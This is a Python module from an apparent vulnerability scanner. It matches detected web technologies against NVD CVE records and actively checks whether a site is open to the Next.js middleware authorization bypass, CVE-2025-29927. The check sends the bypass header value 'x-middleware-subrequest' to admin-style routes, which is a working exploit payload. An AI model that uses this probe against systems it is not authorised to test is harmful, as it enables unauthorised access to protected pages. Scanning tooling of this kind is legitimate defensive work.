"""CVE Engine module adapter for PhantomScan DAG pipeline.

Strict CPE 2.3 correlation matching detected server, framework, and language technologies
against the National Vulnerability Database (NVD).
"""

from __future__ import annotations

import logging
from typing import Any
from urllib.parse import urlparse

from modules.cve_engine import CVEEngine, TechnologyVersion

logger = logging.getLogger(__name__)


def normalize_tech(vendor: str, product: str) -> tuple[str, str]:
    """Map detected web technology labels into canonical CPE vendor and product identifiers."""
    v = vendor.strip().lower()
    p = product.strip().lower()

    if v in ("php",) or p in ("php",):
        return ("php", "php")
    if v in ("tomcat", "apache tomcat", "apache_tomcat") or p in ("tomcat", "apache tomcat", "apache_tomcat"):
        return ("apache", "tomcat")
    if v in ("oracle_http_server", "oracle http server") or p in ("oracle_http_server", "oracle http server"):
        return ("oracle", "http_server")
    if v in ("apache", "apache_http_server", "apache http server") or p in ("http_server", "apache", "httpd"):
        return ("apache", "http_server")
    if v in ("ingress-nginx", "ingress_nginx") or p in ("ingress-nginx", "ingress_nginx"):
        return ("kubernetes", "ingress-nginx")
    if v in ("nginx",) or p in ("nginx",):
        return ("nginx", "nginx")
    if v in ("wordpress",) or p in ("wordpress",):
        return ("wordpress", "wordpress")
    if v in ("openssl",) or p in ("openssl",):
        return ("openssl", "openssl")
    if v in ("log4j",) or p in ("log4j",):
        return ("apache", "log4j")
    if v in ("spring_boot", "spring boot") or p in ("spring_boot", "spring boot"):
        return ("spring", "spring_boot")
    if v in ("spring", "spring_framework", "spring framework") or p in ("spring_framework", "spring"):
        return ("spring", "spring_framework")
    if v in ("confluence", "atlassian") or p in ("confluence", "confluence_server"):
        return ("atlassian", "confluence_server")
    if v in ("drupal",) or p in ("drupal",):
        return ("drupal", "drupal")
    if v in ("next.js", "nextjs", "vercel") or p in ("next.js", "nextjs"):
        return ("vercel", "next.js")
    if v in ("react", "facebook") or p in ("react",):
        return ("facebook", "react")
    if v in ("vite", "vitejs") or p in ("vite",):
        return ("vitejs", "vite")
    if v in ("traefik",) or p in ("traefik",):
        return ("traefik", "traefik")
    if v in ("grafana",) or p in ("grafana",):
        return ("grafana", "grafana")
    if v in ("redis",) or p in ("redis",):
        return ("redis", "redis")
    if v in ("rejetto", "rejetto hfs", "hfs") or p in ("hfs", "http_file_server", "rejetto hfs"):
        return ("rejetto", "http_file_server")
    if v in ("langchain", "langchain-core") or p in ("langchain", "langchain-core"):
        return ("langchain", "langchain-core")
    if v in ("node", "nodejs", "node.js") or p in ("node", "nodejs", "node.js"):
        return ("nodejs", "node.js")
    return (vendor, product)


class CVEEngineScanner:
    """DAG pipeline module that correlates detected technologies with known CVEs via strict CPE matching."""

    def __init__(self, http: Any = None) -> None:
        self.http = http
        self.engine = CVEEngine()

    async def run(
        self,
        base_url: str,
        observations: list[dict[str, Any]],
        **kwargs: Any,
    ) -> list[dict[str, Any]]:
        findings: list[dict[str, Any]] = []
        host = urlparse(base_url).hostname or base_url

        # Extract technologies with versions from observations
        techs_to_check: list[TechnologyVersion] = []
        seen_combos: set[tuple[str, str, str]] = set()

        def _add_tech(raw_vendor: str, raw_product: str, ver: str, count: int) -> None:
            norm_v, norm_p = normalize_tech(raw_vendor, raw_product)
            clean_ver = ver.strip()
            combo = (norm_v.lower(), norm_p.lower(), clean_ver.lower())
            if norm_v and norm_p and clean_ver and combo not in seen_combos:
                seen_combos.add(combo)
                techs_to_check.append(TechnologyVersion(
                    vendor=norm_v, product=norm_p, version=clean_ver, evidence_methods=count
                ))

        for obs in observations:
            name = obs.get("name", "")
            source = obs.get("source", "")
            val = obs.get("value")

            if source in ("tech", "technology", "fingerprint", "profile") or name in ("tech", "technology", "technologies", "tech_stack"):
                if isinstance(val, dict):
                    v = str(val.get("vendor", val.get("name", ""))).strip()
                    p = str(val.get("product", val.get("name", ""))).strip()
                    ver = str(val.get("version", "")).strip()
                    ev_count = int(val.get("evidence_count", val.get("evidence_methods", 1)))
                    _add_tech(v, p, ver, ev_count)
                elif isinstance(val, list):
                    for item in val:
                        if isinstance(item, dict):
                            v = str(item.get("vendor", item.get("name", ""))).strip()
                            p = str(item.get("product", item.get("name", ""))).strip()
                            ver = str(item.get("version", "")).strip()
                            ev_count = int(item.get("evidence_count", item.get("evidence_methods", 1)))
                            _add_tech(v, p, ver, ev_count)

        cvss_min = float(kwargs.get("cvss_min", 0.0) or 0.0)
        for tech in techs_to_check[:10]:
            try:
                cve_findings = await self.engine.lookup_cves(
                    technology=tech,
                    http_client=self.http,
                    target_host=host,
                )
                for f in cve_findings:
                    f_dict = f.to_dict() if hasattr(f, "to_dict") else f
                    if cvss_min > 0:
                        score_val = f_dict.get("cvss_score") or f_dict.get("cvss")
                        if isinstance(score_val, (int, float)) and float(score_val) < cvss_min:
                            continue
                    findings.append(f_dict)
            except Exception as exc:
                logger.debug("CVE lookup for %s %s failed: %s", tech.vendor, tech.product, exc)

        # Active differential verification for Next.js Middleware Auth Bypass (CVE-2025-29927)
        if self.http is not None and not any(f.get("id") == "CVE-2025-29927" for f in findings):
            is_nextjs = any(
                t.vendor == "vercel" and t.product == "next.js"
                for t in techs_to_check
            ) or any(
                "next.js" in str(obs.get("value", "")).lower() or "/_next/" in str(obs.get("value", "")).lower()
                for obs in observations
            ) or bool(kwargs.get("force_all", False))
            if is_nextjs and cvss_min <= 9.1:
                bypass_finding = await self._probe_nextjs_middleware_bypass(base_url, host)
                if bypass_finding:
                    findings.append(bypass_finding)

        return findings

    async def _probe_nextjs_middleware_bypass(
        self,
        base_url: str,
        host: str,
    ) -> dict[str, Any] | None:
        """Actively verify CVE-2025-29927 via strict baseline differential comparison."""
        base = base_url.rstrip("/")
        candidate_routes = ("/admin", "/dashboard", "/api/admin", "/api/users")
        subrequest_values = (
            "middleware:middleware:middleware:middleware:middleware",
            "src/middleware:src/middleware:src/middleware:src/middleware:src/middleware",
        )
        for route in candidate_routes:
            url = f"{base}{route}"
            try:
                baseline = await self.http.get(url, allow_redirects=False, retries=1)
                b_status = getattr(baseline, "status", getattr(baseline, "status_code", 0))
                b_headers = getattr(baseline, "headers", {}) or {}
                b_loc = str(b_headers.get("location", b_headers.get("Location", ""))).lower()
                b_body = baseline.text() if callable(getattr(baseline, "text", None)) else str(getattr(baseline, "body", ""))

                is_protected = b_status in (401, 403) or (
                    b_status in (301, 302, 303, 307, 308)
                    and any(tok in b_loc for tok in ("login", "signin", "auth", "sso"))
                )
                if not is_protected:
                    continue

                for header_val in subrequest_values:
                    probe = await self.http.get(
                        url,
                        headers={"x-middleware-subrequest": header_val},
                        allow_redirects=False,
                        retries=1,
                    )
                    p_status = getattr(probe, "status", getattr(probe, "status_code", 0))
                    p_body = probe.text() if callable(getattr(probe, "text", None)) else str(getattr(probe, "body", ""))
                    if p_status == 200 and len(p_body.strip()) > 0 and p_body != b_body:
                        lower_p = p_body.lower()
                        if "<title>login" in lower_p or "<title>sign in" in lower_p:
                            continue
                        return {
                            "id": "CVE-2025-29927",
                            "title": "CVE-2025-29927: Next.js Middleware Authorization Bypass Verified",
                            "severity": "critical",
                            "confidence": "high",
                            "verification_method": "baseline_differential",
                            "category": "cve",
                            "target": host,
                            "url": url,
                            "evidence": (
                                f"URL: {url}\n"
                                f"Baseline (no x-middleware-subrequest): HTTP {b_status}\n"
                                f"Bypass probe (x-middleware-subrequest: {header_val}): HTTP {p_status} ({len(p_body)} bytes)"
                            ),
                            "recommendation": (
                                "Upgrade Next.js to 15.2.3, 14.2.25, 13.5.9, or 12.3.5 or higher, "
                                "and strip x-middleware-subrequest headers at the reverse proxy/CDN."
                            ),
                            "references": ["https://nvd.nist.gov/vuln/detail/CVE-2025-29927"],
                            "cwe": "CWE-287",
                            "cvss_score": 9.1,
                        }
            except Exception as exc:
                logger.debug("Next.js middleware bypass probe failed on %s: %s", url, exc)
        return None
